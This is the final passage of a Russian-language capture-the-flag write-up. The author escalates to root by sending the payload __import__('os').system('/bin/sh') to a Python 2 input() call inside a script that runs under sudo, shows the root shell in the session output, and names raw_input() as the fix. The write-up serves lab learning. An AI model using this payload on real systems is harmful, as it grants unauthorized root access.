После гуллежа поняла почему оно падает! Скрипт падает с этой ошибкой потому что 
**в **`Python 2` функция `input()` пытается выполнить введённый пользователем текст как код на Python. 
А  не просто прочитать его как строку. То есть от что мы вводим в  `input()` будет выполняться как часть кода! 
</p>

Это фактический  **R**CE.   Так как  `app.py` запускается от `root` через `sudo`,  то я могу выполнить произвольный Python-код от имени root. Можно просто создать новый шел с от root!  Я когда ввела `1+1` , то скрипт упал ошибкой, пытаясь конкатенировать,  что подтверждает все выше сказанное 
</p>

```bash
password_characters = list(characters + secret)
TypeError: cannot concatenate 'str' and 'int' objects
```

> 
 Удаленное выполнение кода (RCE) в Python 2 чаще всего возникает из-за небезопасной работы встроенной функции **`input()`**, небезопасной десериализации (**`pickle`**, **`yaml`**) или прямой передачи пользовательских данных в **`eval()`** и **`exec()`**
 В отличие от Python 3, где `input()` всегда возвращает строку, **в Python 2 функция **`input()`**** автоматически выполняет введенные данные как код Python 
 (по сути работает как `eval(raw_input())`)
Для вызова системных команд или получения шелла используется функция `__import__`

Что мы и делаем и вводим  пайлод: 
</p>

```bash
__import__('os').system('/bin/sh')
```

Запускаем, вводим и мы root! 
</p>

```bash
hansolo@contrabando:~$ sudo /usr/bin/python2 /opt/generator/app.py
Enter the desired length of the password: 12
12
Any words you want to add to the password? __import__('os').system('/bin/sh')
__import__('os').system('/bin/sh')
# id
id
uid=0(root) gid=0(root) groups=0(root)
```

Дальше просто читаем `root/root.txt`  получаем флаг и сдаем их

![img](images/fc727b65_image.png)

# Мини-вывод

Все тачка решена. 
Мне очень понравилась цепочка начиная  Docker Escape до LPE.  Мне удалось получить рут из-за отсутствия  должной фильтрации на каждом этапе. Начиная с первой **CVE-2023-25690** до получения root. Так как если в строке `input(" ")` был бы указан предопределен тип вводимых данных вот так  `raw_input("")`, то это защитило бы от RCE.